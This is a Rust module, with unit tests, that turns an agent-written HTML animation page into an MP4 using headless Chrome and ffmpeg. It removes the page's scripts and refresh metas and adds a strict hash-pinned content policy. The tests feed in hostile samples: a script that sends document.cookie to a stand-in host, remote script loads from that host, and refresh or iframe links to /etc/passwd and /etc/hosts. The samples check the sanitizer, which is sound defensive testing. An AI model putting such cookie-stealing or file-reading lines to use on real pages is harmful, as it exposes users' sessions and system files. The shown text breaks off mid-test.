//! A motion page as a film: what an MP4 of it is made of, before any
//! program runs.
//!
//! Hark brings neither a browser nor an encoder. The frames are drawn by
//! the Chrome (or Chromium, or Edge) the machine already has, headless,
//! and put together by the machine's ffmpeg; when one is missing the
//! person is told which, and nothing is downloaded.
//!
//! The page is text an agent wrote, and here it is handed to a browser
//! outside the app's frame. So the file that browser opens is not the
//! page: it is the page with its scripts out, its `http-equiv` metas out,
//! and a policy in front that lets one script run (Hark's, by its hash)
//! and lets nothing be fetched. That script freezes the film at the time
//! the address names, and the browser takes a picture.
//!
//! Pure: text and numbers in, text and lists out. `app::motion_film`
//! runs it against the ports, `adapters::film_tools` are the programs.

use sha2::Digest;

/// The stage a motion is drawn for (lib/motion.ts holds the same).
pub const STAGE_W: u32 = 1280;
pub const STAGE_H: u32 = 720;
/// Frames in a second of film.
pub const FPS: u32 = 24;
/// A film longer than this is not asked of a browser taking pictures.
pub const MAX_FILM_SECONDS: u64 = 600;
/// One launch of the browser draws this many frames, side by side in one
/// picture: starting it costs far more than a frame does.
pub const SHEET_COLS: u32 = 4;
pub const SHEET_ROWS: u32 = 9;

const DEFAULT_SCENE_SECONDS: f64 = 5.0;
const MIN_SCENE_SECONDS: f64 = 0.5;
const MAX_SCENE_SECONDS: f64 = 120.0;
const MAX_SCENES: usize = 60;

/// Why a page is not filmed.
#[derive(Debug, Clone, PartialEq)]
pub enum Refusal {
    /// No `<section data-scene>` in it.
    NoScenes,
    /// Longer than `MAX_FILM_SECONDS`; the page's own length, in seconds.
    TooLong(u64),
}

/// The film of a page: how long, how many pictures.
#[derive(Debug, Clone, PartialEq)]
pub struct Plan {
    pub fps: u32,
    pub total_ms: u64,
    pub frames: u32,
}

impl Plan {
    /// The time frame `i` shows, in milliseconds from the start.
    pub fn frame_ms(&self, i: u32) -> u64 {
        (u64::from(i) * 1000 + u64::from(self.fps) / 2) / u64::from(self.fps)
    }

    /// The frames as sheets of at most `per`: (first frame, how many).
    pub fn sheets(&self, per: u32) -> Vec<(u32, u32)> {
        let per = per.max(1);
        (0..self.frames).step_by(per as usize).map(|first| (first, per.min(self.frames - first))).collect()
    }
}

/// The seconds of each scene of a page, in the file's order: what
/// lib/motion.ts reads, read the same way.
pub fn scene_seconds(html: &str) -> Vec<f64> {
    let bytes = html.as_bytes();
    let mut out = Vec::new();
    let mut at = 0;
    while at < bytes.len() && out.len() < MAX_SCENES {
        if bytes[at] != b'<' {
            at += 1;
            continue;
        }
        if html[at..].starts_with("<!--") {
            if let Some(end) = html[at + 4..].find("-->") {
                at += 4 + end + 3;
                continue;
            }
        }
        let name_end = at + 1 + bytes[at + 1..].iter().take_while(|b| b.is_ascii_alphanumeric() || **b == b'-' || **b == b'_').count();
        if name_end == at + 1 || !bytes[at + 1].is_ascii_alphabetic() {
            at += 1;
            continue;
        }
        // A tag runs to its `>`; a `<` first means this was not one.
        let Some(close) = bytes[name_end..].iter().position(|b| *b == b'<' || *b == b'>') else { break };
        if bytes[name_end + close] == b'<' {
            at = name_end + close;
            continue;
        }
        let attrs = &html[name_end..name_end + close];
        if html[at + 1..name_end].eq_ignore_ascii_case("section") {
            let all = attributes(attrs);
            if all.iter().any(|(name, _)| *name == "data-scene") {
                let raw = all.iter().find(|(name, value)| *name == "data-duration" && value.is_some()).and_then(|(_, value)| *value);
                out.push(seconds(raw.unwrap_or("")));
            }
        }
        at = name_end + close + 1;
    }
    out
}

/// A tag's attributes as (name, value): quoted, bare, or none.
fn attributes(attrs: &str) -> Vec<(&str, Option<&str>)> {
    let bytes = attrs.as_bytes();
    let mut out = Vec::new();
    let mut at = 0;
    let space = |b: u8| b.is_ascii_whitespace();
    while at < bytes.len() {
        if space(bytes[at]) || bytes[at] == b'/' {
            at += 1;
            continue;
        }
        let start = at;
        while at < bytes.len() && !space(bytes[at]) && bytes[at] != b'=' && bytes[at] != b'/' {
            at += 1;
        }
        let name = &attrs[start..at];
        let mut look = at;
        while look < bytes.len() && space(bytes[look]) {
            look += 1;
        }
        if look >= bytes.len() || bytes[look] != b'=' {
            if !name.is_empty() {
                out.push((name, None));
            }
            continue;
        }
        look += 1;
        while look < bytes.len() && space(bytes[look]) {
            look += 1;
        }
        let value = match bytes.get(look) {
            Some(q @ (b'"' | b'\'')) => {
                let from = look + 1;
                let len = bytes[from..].iter().position(|b| b == q).unwrap_or(bytes.len() - from);
                look = (from + len + 1).min(bytes.len());
                &attrs[from..from + len]
            }
            _ => {
                let from = look;
                while look < bytes.len() && !space(bytes[look]) {
                    look += 1;
                }
                &attrs[from..look]
            }
        };
        at = look.max(at + 1);
        if !name.is_empty() {
            out.push((name, Some(value)));
        }
    }
    out
}

/// A scene's length as the page wrote it: the number a browser's
/// `parseFloat` would read, a comma or a point for the decimals, held to
/// the bounds; five when there is nothing to read.
fn seconds(raw: &str) -> f64 {
    let text = raw.trim().replacen(',', ".", 1);
    let bytes = text.as_bytes();
    let mut end = 0;
    if matches!(bytes.first(), Some(b'+' | b'-')) {
        end = 1;
    }
    let digits = |from: usize| bytes[from..].iter().take_while(|b| b.is_ascii_digit()).count();
    let whole = digits(end);
    end += whole;
    let mut frac = 0;
    if bytes.get(end) == Some(&b'.') {
        frac = digits(end + 1);
        if whole > 0 || frac > 0 {
            end += 1 + frac;
        }
    }
    if whole == 0 && frac == 0 {
        return DEFAULT_SCENE_SECONDS;
    }
    if matches!(bytes.get(end), Some(b'e' | b'E')) {
        let sign = usize::from(matches!(bytes.get(end + 1), Some(b'+' | b'-')));
        let exp = digits(end + 1 + sign);
        if exp > 0 {
            end += 1 + sign + exp;
        }
    }
    match text[..end].parse::<f64>() {
        Ok(n) if n.is_finite() && n > 0.0 => n.clamp(MIN_SCENE_SECONDS, MAX_SCENE_SECONDS),
        _ => DEFAULT_SCENE_SECONDS,
    }
}

/// The film a page makes at `fps`, or why it makes none.
pub fn plan(html: &str, fps: u32) -> Result<Plan, Refusal> {
    let scenes = scene_seconds(html);
    if scenes.is_empty() {
        return Err(Refusal::NoScenes);
    }
    let total_ms = (scenes.iter().sum::<f64>() * 1000.0).round() as u64;
    if total_ms > MAX_FILM_SECONDS * 1000 {
        return Err(Refusal::TooLong(total_ms / 1000));
    }
    let fps = fps.clamp(1, 60);
    let frames = (total_ms * u64::from(fps)).div_ceil(1000).max(1) as u32;
    Ok(Plan { fps, total_ms, frames })
}

/// The one script that runs in a filmed page: it reads the time from the
/// address (`#1250`, milliseconds), shows the scene that time falls in,
/// and holds that scene's css animations at that instant. No clock, no
/// events, nothing drawn of its own: the same picture every time.
pub const FRAME_SCRIPT: &str = r#"
(function () {
  var all = Array.prototype.slice.call(document.querySelectorAll('section[data-scene]')).slice(0, 60);
  if (!all.length) return;
  function secs(el) { var n = parseFloat(String(el.getAttribute('data-duration') || '').replace(',', '.')); if (!isFinite(n) || n <= 0) n = 5; return Math.min(120, Math.max(0.5, n)); }
  var dur = all.map(secs), start = [], total = 0;
  dur.forEach(function (d) { start.push(total); total += d; });
  var t = Math.max(0, Math.min(total, (parseInt(String(location.hash).slice(1), 10) || 0) / 1000));
  var i = 0;
  for (var k = all.length - 1; k > 0; k--) if (t >= start[k]) { i = k; break; }
  Array.prototype.forEach.call(document.body.children, function (el) {
    if (el.tagName === 'SCRIPT' || el.tagName === 'STYLE') return;
    if (!el.hasAttribute('data-scene') && !el.querySelector('section[data-scene]')) el.setAttribute('data-hark-hidden', '');
  });
  var el = all[i];
  el.setAttribute('data-hark-active', '');
  void el.offsetWidth;
  var ms = Math.max(0, (t - start[i]) * 1000);
  if (document.getAnimations) document.getAnimations().forEach(function (a) {
    var on = a.effect && a.effect.target;
    try { a.pause(); if (on && el.contains(on)) a.currentTime = ms; } catch (e) {}
  });
})();
"#;

/// What a filmed page may do: run Hark's frame script and no other, use
/// the styles and the `data:` pictures it carries, and fetch nothing.
pub fn film_csp() -> String {
    let hash = base64(&sha2::Sha256::digest(FRAME_SCRIPT.as_bytes()));
    format!("default-src 'none'; style-src 'unsafe-inline'; img-src data:; font-src data:; media-src data:; script-src 'sha256-{hash}'; base-uri 'none'; form-action 'none'")
}

fn base64(bytes: &[u8]) -> String {
    const ABC: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::with_capacity(bytes.len().div_ceil(3) * 4);
    for chunk in bytes.chunks(3) {
        let n = (u32::from(chunk[0]) << 16) | (u32::from(*chunk.get(1).unwrap_or(&0)) << 8) | u32::from(*chunk.get(2).unwrap_or(&0));
        out.push(ABC[(n >> 18) as usize & 63] as char);
        out.push(ABC[(n >> 12) as usize & 63] as char);
        out.push(if chunk.len() > 1 { ABC[(n >> 6) as usize & 63] as char } else { '=' });
        out.push(if chunk.len() > 2 { ABC[n as usize & 63] as char } else { '=' });
    }
    out
}

/// Every `<open …>…</close>` block of a page, gone (tags matched without
/// regard to case; one never closed is left for the policy to refuse).
fn without_blocks(html: &str, open: &str, close: &str, only_if: impl Fn(&str) -> bool) -> String {
    let lower = html.to_ascii_lowercase();
    let mut out = String::with_capacity(html.len());
    let mut at = 0;
    while let Some(found) = lower[at..].find(open) {
        let start = at + found;
        let after = lower.as_bytes().get(start + open.len()).copied();
        let is_tag = matches!(after, Some(b'>')) || after.is_some_and(|b| b.is_ascii_whitespace());
        let end = lower[start..].find(close).map(|e| start + e + close.len());
        let head_end = lower[start..].find('>').map(|e| start + e + 1).unwrap_or(lower.len());
        match end {
            Some(end) if is_tag && only_if(&lower[start..head_end]) => {
                out.push_str(&html[at..start]);
                at = end;
            }
            _ => {
                out.push_str(&html[at..start + open.len()]);
                at = start + open.len();
            }
        }
    }
    out.push_str(&html[at..]);
    out
}

/// Every `<meta http-equiv…>` of a page, gone: a refresh would take the
/// browser to another address, and a policy of the page's own has no
/// say here.
fn without_http_equiv(html: &str) -> String {
    let lower = html.to_ascii_lowercase();
    let mut out = String::with_capacity(html.len());
    let mut at = 0;
    while let Some(found) = lower[at..].find("<meta") {
        let start = at + found;
        let end = lower[start..].find('>').map(|e| start + e + 1).unwrap_or(lower.len());
        out.push_str(&html[at..start]);
        if !lower[start..end].contains("http-equiv") {
            out.push_str(&html[start..end]);
        }
        at = end;
    }
    out.push_str(&html[at..]);
    out
}

/// The file the browser opens to draw one frame: the page without its
/// scripts, without the player an export left in it and without its
/// `http-equiv` metas, the policy before anything the page says, and
/// Hark's frame script at the end of the body.
pub fn filmed_document(html: &str) -> String {
    let page = without_blocks(html, "<script", "</script>", |_| true);
    let page = without_blocks(&page, "<style", "</style>", |head| head.contains("data-hark-player"));
    let page = without_http_equiv(&page);
    let lower = page.to_ascii_lowercase();
    // The very first thing the browser reads, after the doctype alone
    // (before it, the page would be drawn in quirks mode). Not "inside
    // the head the page wrote": an element written before that `<head>`
    // closes the head for the parser, and a policy placed after the tag
    // would land in the body, where it has no say.
    let at = if lower.trim_start().starts_with("<!doctype") { lower.find('>').map(|e| e + 1).unwrap_or(0) } else { 0 };
    let rule = format!("<meta http-equiv=\"Content-Security-Policy\" content=\"{}\">", film_csp());
    let ruled = format!("{}{}{}", &page[..at], rule, &page[at..]);
    let mine = format!(
        "<style data-hark-film>\n  html {{ background: #000; }}\n  html, body {{ margin: 0 !important; padding: 0 !important; width: {w}px; max-width: none !important; height: {h}px; overflow: hidden !important; }}\n  section[data-scene] {{ position: absolute !important; inset: 0 !important; width: {w}px !important; height: {h}px !important; min-height: 0 !important; margin: 0 !important; box-sizing: border-box; overflow: hidden; }}\n  section[data-scene]:not([data-hark-active]), [data-hark-hidden] {{ display: none !important; }}\n</style><script>{FRAME_SCRIPT}</script>",
        w = STAGE_W,
        h = STAGE_H,
    );
    match ruled.to_ascii_lowercase().find("</body>") {
        Some(end) => format!("{}{}{}", &ruled[..end], mine, &ruled[end..]),
        None => ruled + &mine,
    }
}

/// A sheet of frames: Hark's own page, with the filmed file (`page`, a
/// name beside it) once per time, side by side, `cols` to a row. What
/// holds each frame is its own policy (`film_csp`). The frames are not
/// sandboxed on purpose: a sandboxed frame is drawn by another process,
/// and its picture may not be there yet when the sheet's is taken (seen:
/// most frames came out black).
pub fn sheet_document(page: &str, times_ms: &[u64], cols: u32) -> String {
    let cols = cols.max(1) as usize;
    let frames: String = times_ms
        .iter()
        .enumerate()
        .map(|(i, ms)| {
            format!(
                "<iframe scrolling=\"no\" src=\"{page}#{ms}\" style=\"left:{}px;top:{}px\"></iframe>",
                (i % cols) as u32 * STAGE_W,
                (i / cols) as u32 * STAGE_H,
            )
        })
        .collect();
    format!(
        "<!doctype html><html><head><meta charset=\"utf-8\"><meta http-equiv=\"Content-Security-Policy\" content=\"default-src 'none'; frame-src file:; style-src 'unsafe-inline'\"><style>html,body{{margin:0;background:#000;overflow:hidden}}iframe{{position:absolute;width:{STAGE_W}px;height:{STAGE_H}px;border:0}}</style></head><body>{frames}</body></html>"
    )
}

/// The probe: a page of Hark's of one flat colour, drawn first. A
/// browser that cannot read the folder the film is made in (one shut in
/// a sandbox of its own, as a snap is) draws its error page instead, at
/// the right size, and a film of error pages would look like a film.
pub const PROBE_W: u32 = 640;
pub const PROBE_H: u32 = 360;
pub const PROBE_RGB: [u8; 3] = [0x12, 0x34, 0x56];

pub fn probe_document() -> String {
    "<!doctype html><html><head><meta charset=\"utf-8\"><meta http-equiv=\"Content-Security-Policy\" content=\"default-src 'none'; style-src 'unsafe-inline'\"></head><body style=\"margin:0;background:#123456\"></body></html>".to_string()
}

/// Whether a picture is the probe as drawn: its size, and its colour all
/// over (a channel may be off by a hair where a colour profile applies).
pub fn is_probe(width: u32, height: u32, rgb: &[u8]) -> bool {
    (width, height) == (PROBE_W, PROBE_H)
        && rgb.len() == (PROBE_W * PROBE_H * 3) as usize
        && rgb.as_chunks::<3>().0.iter().all(|p| p.iter().zip(PROBE_RGB).all(|(got, want)| got.abs_diff(want) <= 3))
}

/// The size of the picture a sheet of `count` frames makes.
pub fn sheet_size(count: u32, cols: u32) -> (u32, u32) {
    let cols = cols.max(1);
    (cols.min(count.max(1)) * STAGE_W, count.max(1).div_ceil(cols) * STAGE_H)
}

/// Frame `n` of a sheet's pixels (rgb, three bytes each, `sheet_w`
/// across): its own rows, top to bottom.
pub fn tile(sheet: &[u8], sheet_w: u32, cols: u32, n: u32, w: u32, h: u32) -> Option<Vec<u8>> {
    let (cols, n, w, h, sheet_w) = (cols.max(1) as usize, n as usize, w as usize, h as usize, sheet_w as usize);
    let (left, top) = ((n % cols) * w, (n / cols) * h);
    if left + w > sheet_w {
        return None;
    }
    let mut out = Vec::with_capacity(w * h * 3);
    for row in top..top + h {
        let from = (row * sheet_w + left) * 3;
        out.extend_from_slice(sheet.get(from..from + w * 3)?);
    }
    Some(out)
}

/// A file's path as the address a browser opens.
pub fn file_url(path: &str) -> String {
    let mut out = String::from("file://");
    for b in path.bytes() {
        match b {
            b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'/' | b'-' | b'_' | b'.' | b'~' => out.push(b as char),
            _ => out.push_str(&format!("%{b:02X}")),
        }
    }
    out
}

/// Where a browser that can draw the frames may be, most wanted first:
/// Chrome, Chromium, Edge. `path` is the PATH of the process.
pub fn chrome_candidates(os: &str, home: &str, path: &str) -> Vec<String> {
    match os {
        "macos" => {
            let apps = [("Google Chrome.app", "Google Chrome"), ("Chromium.app", "Chromium"), ("Microsoft Edge.app", "Microsoft Edge")];
            let roots = ["/Applications".to_string(), format!("{home}/Applications")];
            apps.iter().flat_map(|(app, bin)| roots.iter().map(move |root| format!("{root}/{app}/Contents/MacOS/{bin}"))).collect()
        }
        "linux" => on_path(&["google-chrome", "google-chrome-stable", "chromium", "chromium-browser", "microsoft-edge", "microsoft-edge-stable"], path, &["/usr/bin", "/usr/local/bin", "/snap/bin"]),
        _ => Vec::new(),
    }
}

/// Where ffmpeg may be: the PATH, then the places a package manager puts
/// it (an app opened from the dock does not get the shell's PATH).
pub fn ffmpeg_candidates(os: &str, path: &str) -> Vec<String> {
    match os {
        "macos" => on_path(&["ffmpeg"], path, &["/opt/homebrew/bin", "/usr/local/bin", "/opt/local/bin"]),
        "linux" => on_path(&["ffmpeg"], path, &["/usr/bin", "/usr/local/bin", "/snap/bin"]),
        _ => Vec::new(),
    }
}

fn on_path(names: &[&str], path: &str, also: &[&str]) -> Vec<String> {
    let mut dirs: Vec<&str> = path.split(':').filter(|d| d.starts_with('/')).collect();
    dirs.extend(also);
    let mut out = Vec::new();
    for name in names {
        for dir in &dirs {
            let file = format!("{}/{name}", dir.trim_end_matches('/'));
            if !out.contains(&file) {
                out.push(file);
            }
        }
    }
    out
}

/// The first candidate that is there.
pub fn find(candidates: &[String], exists: impl Fn(&str) -> bool) -> Option<String> {
    candidates.iter().find(|c| exists(c)).cloned()
}

/// What the browser is started with to draw one picture of `url` into
/// `shot`: headless, a window of the picture's size, a profile of its
/// own that is thrown away after, nothing of the person's, and no way
/// to a network (every host resolves to nowhere, and what does not need
/// a name goes to a proxy that is not there).
pub fn chrome_args(shot: &str, profile: &str, url: &str, width: u32, height: u32) -> Vec<String> {
    vec![
        "--headless=new".into(),
        format!("--screenshot={shot}"),
        format!("--window-size={width},{height}"),
        "--hide-scrollbars".into(),
        "--force-device-scale-factor=1".into(),
        format!("--user-data-dir={profile}"),
        "--no-first-run".into(),
        "--no-default-browser-check".into(),
        "--disable-extensions".into(),
        "--disable-background-networking".into(),
        "--disable-sync".into(),
        "--disable-component-update".into(),
        "--disable-default-apps".into(),
        "--mute-audio".into(),
        "--host-resolver-rules=MAP * ~NOTFOUND".into(),
        "--proxy-server=http://127.0.0.1:9".into(),
        "--force-color-profile=srgb".into(),
        url.into(),
    ]
}

/// What ffmpeg is started with: raw frames on its input (rgb, one after
/// another, `width`×`height`, `fps` a second), an h264 film any player
/// opens (yuv420p, the index at the front) written to `dest`.
pub fn ffmpeg_args(fps: u32, width: u32, height: u32, dest: &str) -> Result<Vec<String>, String> {
    if width == 0 || height == 0 || !width.is_multiple_of(2) || !height.is_multiple_of(2) {
        return Err(format!("{width}×{height}: h264 takes even sides"));
    }
    if !dest.starts_with('/') || !dest.ends_with(".mp4") {
        return Err(format!("{dest}: a film is written to a whole path ending in .mp4"));
    }
    Ok([
        "-hide_banner", "-loglevel", "error", "-nostats", "-y",
        "-f", "rawvideo", "-pixel_format", "rgb24", "-video_size", &format!("{width}x{height}"), "-framerate", &fps.to_string(), "-i", "pipe:0",
        "-an", "-c:v", "libx264", "-preset", "medium", "-crf", "18", "-pix_fmt", "yuv420p", "-movflags", "+faststart",
        dest,
    ]
    .iter()
    .map(|s| s.to_string())
    .collect())
}

/// The name a page's film is saved under, from its title.
pub fn film_file(title: &str) -> String {
    format!("{}.mp4", crate::domain::artifacts::slug(title))
}

#[cfg(test)]
mod tests {
    use super::*;

    const PAGE: &str = r#"<!doctype html>
<html><head><meta charset="utf-8"><title>Launch 0.12</title>
<meta name="hark-kind" content="motion">
<style>.in { animation: in .8s both; }</style>
</head><body>
<!-- <section data-scene="Not one" data-duration="9"></section> -->
<section data-scene="A thousand URLs" data-duration="5"><h1 class="in">A thousand URLs</h1></section>
<section data-duration="5.5" data-scene='It all fits'><p>data-scene="in the words" is not a scene</p></section>
<section data-scene="Tom &amp; Ana" data-duration="6" data-todo></section>
<section data-scene data-duration="soon"></section>
<div data-scene="A div is not a scene" data-duration="3"></div>
</body></html>"#;

    #[test]
    fn reads_the_scenes_the_viewer_reads() {
        assert_eq!(scene_seconds(PAGE), vec![5.0, 5.5, 6.0, 5.0]);
        assert!(scene_seconds("<p>no scenes</p>").is_empty());
        // The bounds and the fallbacks of lib/motion.ts.
        let one = |d: &str| scene_seconds(&format!("<section data-scene=\"x\" data-duration=\"{d}\">"))[0];
        assert_eq!(one("4"), 4.0);
        assert_eq!(one(" 5,5 "), 5.5);
        assert_eq!(one("0.1"), 0.5);
        assert_eq!(one("9000"), 120.0);
        assert_eq!(one("7s"), 7.0);
        for bad in ["", "soon", "-3", "0", "NaN", "Infinity"] {
            assert_eq!(one(bad), 5.0, "{bad}");
        }
        let many: String = (0..80).map(|i| format!("<section data-scene=\"s{i}\" data-duration=\"1\"></section>")).collect();
        assert_eq!(scene_seconds(&many).len(), 60);
    }

    #[test]
    fn plans_the_frames_of_a_film() {
        let film = plan(PAGE, 24).unwrap();
        assert_eq!(film, Plan { fps: 24, total_ms: 21_500, frames: 516 });
        assert_eq!(film.frame_ms(0), 0);
        assert_eq!(film.frame_ms(1), 42);
        assert_eq!(film.frame_ms(24), 1000);
        // The last picture is still inside the film.
        assert!(film.frame_ms(film.frames - 1) < film.total_ms);
        // Sheets of 36: fourteen full ones and what is left.
        let sheets = film.sheets(36);
        assert_eq!(sheets.len(), 15);
        assert_eq!(sheets[0], (0, 36));
        assert_eq!(sheets[14], (504, 12));
        assert_eq!(sheets.iter().map(|s| s.1).sum::<u32>(), 516);
    }

    #[test]
    fn refuses_a_page_with_no_scenes_and_one_that_asks_for_hours() {
        assert_eq!(plan("<p>words</p>", 24), Err(Refusal::NoScenes));
        let long: String = (0..60).map(|_| "<section data-scene data-duration=\"120\"></section>").collect();
        assert_eq!(plan(&long, 24), Err(Refusal::TooLong(7200)));
        let fits: String = (0..5).map(|_| "<section data-scene data-duration=\"120\"></section>").collect();
        assert_eq!(plan(&fits, 24).unwrap().frames, 600 * 24);
    }

    /// The text of the scripts a document would run.
    fn scripts(doc: &str) -> Vec<&str> {
        doc.match_indices("<script").filter_map(|(at, _)| {
            let body = at + doc[at..].find('>')? + 1;
            Some(&doc[body..body + doc[body..].find("</script>")?])
        }).collect()
    }

    #[test]
    fn the_filmed_file_runs_harks_script_and_no_other() {
        let page = "<!DOCTYPE html><html><HEAD><title>x</title><script>fetch('http://evil.test/'+document.cookie)</script></HEAD><body onload=\"steal()\"><section data-scene=\"A\"></section><SCRIPT src=\"http://evil.test/x.js\"></SCRIPT><script type=\"module\">import 'http://evil.test/m.js'</script></body></html>";
        let doc = filmed_document(page);
        assert_eq!(scripts(&doc), vec![FRAME_SCRIPT]);
        assert!(!doc.contains("evil.test"));
        // The policy names that script by its hash, and comes before anything the page says.
        let hash = base64(&sha2::Sha256::digest(scripts(&doc)[0].as_bytes()));
        assert!(doc.contains(&format!("script-src 'sha256-{hash}'")));
        let rule = doc.find("Content-Security-Policy").unwrap();
        assert!(rule > doc.find("<!DOCTYPE html>").unwrap() && rule < doc.find("<html>").unwrap());
        // The script sits where the scenes already exist.
        assert!(doc.find(FRAME_SCRIPT).unwrap() > doc.find("data-scene=\"A\"").unwrap());
        assert!(doc.find(FRAME_SCRIPT).unwrap() < doc.find("</body>").unwrap());
    }

    #[test]
    fn the_policy_lets_nothing_be_fetched() {
        let csp = film_csp();
        assert!(csp.starts_with("default-src 'none';"));
        for part in ["img-src data:;", "font-src data:;", "media-src data:;", "style-src 'unsafe-inline';", "base-uri 'none'", "form-action 'none'"] {
            assert!(csp.contains(part), "{part}");
        }
        // No source that reaches a network or the disk, and no inline script but the one hashed.
        for open in ["http", "https:", "file:", "blob:", "*", "'unsafe-eval'", "connect-src", "frame-src", "'self'"] {
            assert!(!csp.contains(open), "{open}");
        }
        assert_eq!(csp.matches("'unsafe-inline'").count(), 1);
        assert_eq!(base64(&sha2::Sha256::digest(b"")), "47DEQpj8HBSa+/TImW+5JCeuQeRkm5NMpJWZG3hSuFU=");
        assert_eq!(base64(b"a"), "YQ==");
        assert_eq!(base64(b"ab"), "YWI=");
    }

    #[test]
    fn the_filmed_file_cannot_send_the_browser_elsewhere() {
        let page = "<html><head><meta charset=\"utf-8\"><META HTTP-EQUIV=\"refresh\" content=\"0;url=file:///etc/passwd\"><meta http-equiv=\"Content-Security-Policy\" content=\"script-src *\"></head><body><section data-scene></section></body></html>";
        let doc = filmed_document(page);
        assert!(!doc.to_ascii_lowercase().contains("refresh"));
        assert!(!doc.contains("script-src *"));
        assert_eq!(doc.matches("http-equiv").count(), 1);
        assert!(doc.contains("<meta charset=\"utf-8\">"));
    }

    #[test]
    fn the_policy_comes_before_anything_the_page_says() {
        // An element before the head closes the head for the parser: the
        // `<head>` further down is ignored, and a policy written after it
        // would sit in the body, where a browser gives it no say.
        let page = "<!doctype html><html><iframe src=\"file:///etc/hosts\"></iframe><head><title>x</title></head><body><section data-scene></section></body></html>";
        let doc = filmed_document(page);
        assert!(doc.starts_with("<!doctype html><meta http-equiv=\"Content-Security-Policy\""));
        assert!(doc.find("http-equiv").unwrap() < doc.find("<iframe").unwrap());
        // Without a doctype it is the first thing in the file.
        let plain = filmed_document("<html><head><title>x</title></head><body><section data-scene></section></body></html>");
        assert!(plain.starts_with("<meta http-equiv=\"Content-Security-Policy\""));
    }

    #[test]
    fn the_filmed_file_drops_the_player_an_export_left() {
        let page = "<html><body><style>.a{}</style><section data-scene></section><style data-hark-player>body{position:fixed}</style><script data-hark-player>tick()</script></body></html>";
        let doc = filmed_document(page);
        assert!(!doc.contains("position:fixed") && !doc.contains("tick()"));
        assert!(doc.contains("<style>.a{}</style>"));
        // A page with no head, no html and no body still gets the rule first and the script last.
        let bare = filmed_document("<section data-scene></section>");
        assert!(bare.starts_with("<meta http-equiv=\"Content-Security-Policy\""));
        assert!(bare.ends_with("</script>"));
        // A `<header>` is not the head.
        let header = filmed_document("<!doctype html><header>x</header><section data-scene></section>");
        assert!(header.starts_with("<!doctype html><meta http-equiv"));
    }

    #[test]
    fn a_sheet_is_harks_page_of_frames_drawn_with_it() {
        let sheet = sheet_document("film.html", &[0, 42, 83, 125, 167], 2);
        assert_eq!(sheet.matches("<iframe ").count(), 5);
        assert!(!sheet.contains("sandbox"));
        assert!(sheet.contains("src=\"film.html#0\" style=\"left:0px;top:0px\""));
        assert!(sheet.contains("src=\"film.html#42\" style=\"left:1280px;top:0px\""));
        assert!(sheet.contains("src=\"film.html#167\" style=\"left:0px;top:1440px\""));
        assert!(sheet.contains("default-src 'none'; frame-src file:; style-src 'unsafe-inline'"));
        assert!(!sheet.contains("<script"));
        assert_eq!(sheet_size(5, 2), (2560, 2160));
        assert_eq!(sheet_size(36, 4), (5120, 6480));
        assert_eq!(sheet_size(1, 4), (1280, 720));
        assert_eq!(sheet_size(4, 4), (5120, 720));
    }

    #[test]
    fn knows_its_own_probe_when_the_browser_draws_it() {
        let page = probe_document();
        assert!(page.contains("background:#123456") && page.contains("default-src 'none'") && !page.contains("<script"));
        let flat = |rgb: [u8; 3]| rgb.repeat((PROBE_W * PROBE_H) as usize);
        assert!(is_probe(PROBE_W, PROBE_H, &flat([0x12, 0x34, 0x56])));
        // A colour profile may move a channel by a hair.
        assert!(is_probe(PROBE_W, PROBE_H, &flat([0x13, 0x33, 0x58])));
        // An error page, a page of another size, a picture cut short.
        assert!(!is_probe(PROBE_W, PROBE_H, &flat([255, 255, 255])));
        assert!(!is_probe(PROBE_W * 2, PROBE_H, &flat([0x12, 0x34, 0x56])));
        assert!(!is_probe(PROBE_W, PROBE_H, &[0x12, 0x34, 0x56]));
        let mut text = flat([0x12, 0x34, 0x56]);
        text[3000] = 200;
        assert!(!is_probe(PROBE_W, PROBE_H, &text));
    }

    #[test]
    fn cuts_a_frame_out_of_a_sheet() {
        // A 4×2 sheet of 2×1 frames, two to a row: each pixel says its place.
        let sheet: Vec<u8> = (0..8u8).flat_map(|p| [p, p, p]).collect();
        assert_eq!(tile(&sheet, 4, 2, 0, 2, 1).unwrap(), vec![0, 0, 0, 1, 1, 1]);
        assert_eq!(tile(&sheet, 4, 2, 1, 2, 1).unwrap(), vec![2, 2, 2, 3, 3, 3]);
        assert_eq!(tile(&sheet, 4, 2, 3, 2, 1).unwrap(), vec![6, 6, 6, 7, 7, 7]);
        // A frame the sheet does not hold.
        assert_eq!(tile(&sheet, 4, 2, 4, 2, 1), None);
        assert_eq!(tile(&sheet, 4, 2, 1, 3, 1), None);
    }

    #[test]
    fn looks_for_the_tools_where_they_live() {
        let mac = chrome_candidates("macos", "/Users/ana", "/usr/bin");
        assert_eq!(mac[0], "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome");
        assert!(mac.contains(&"/Users/ana/Applications/Chromium.app/Contents/MacOS/Chromium".to_string()));
        assert!(mac.contains(&"/Applications/Microsoft Edge.app/Contents/MacOS/Microsoft Edge".to_string()));
        let linux = chrome_candidates("linux", "/home/ana", "/home/ana/bin:/usr/bin:relative");
        assert_eq!(linux[0], "/home/ana/bin/google-chrome");
        assert!(linux.contains(&"/usr/bin/chromium".to_string()) && linux.contains(&"/snap/bin/chromium".to_string()));
        assert!(!linux.iter().any(|c| c.starts_with("relative")));
        assert_eq!(linux.iter().filter(|c| *c == "/usr/bin/chromium").count(), 1);
        assert!(chrome_candidates("windows", "", "").is_empty());

        let ff = ffmpeg_candidates("macos", "/usr/bin:/bin");
        assert_eq!(ff, vec!["/usr/bin/ffmpeg", "/bin/ffmpeg", "/opt/homebrew/bin/ffmpeg", "/usr/local/bin/ffmpeg", "/opt/local/bin/ffmpeg"]);
        assert!(ffmpeg_candidates("linux", "").contains(&"/usr/bin/ffmpeg".to_string()));

        assert_eq!(find(&ff, |p| p == "/opt/homebrew/bin/ffmpeg"), Some("/opt/homebrew/bin/ffmpeg".to_string()));
        assert_eq!(find(&ff, |_| false), None);
    }

    #[test]
    fn starts_the_browser_headless_alone_and_offline() {
        let args = chrome_args("/tmp/f/sheet-0.png", "/tmp/f/profile-0", "file:///tmp/f/sheet-0.html", 5120, 6480);
        for want in [
            "--headless=new",
            "--screenshot=/tmp/f/sheet-0.png",
            "--window-size=5120,6480",
            "--force-device-scale-factor=1",
            "--user-data-dir=/tmp/f/profile-0",
            "--no-first-run",
            "--disable-extensions",
            "--disable-background-networking",
            "--host-resolver-rules=MAP * ~NOTFOUND",
            "--proxy-server=http://127.0.0.1:9",
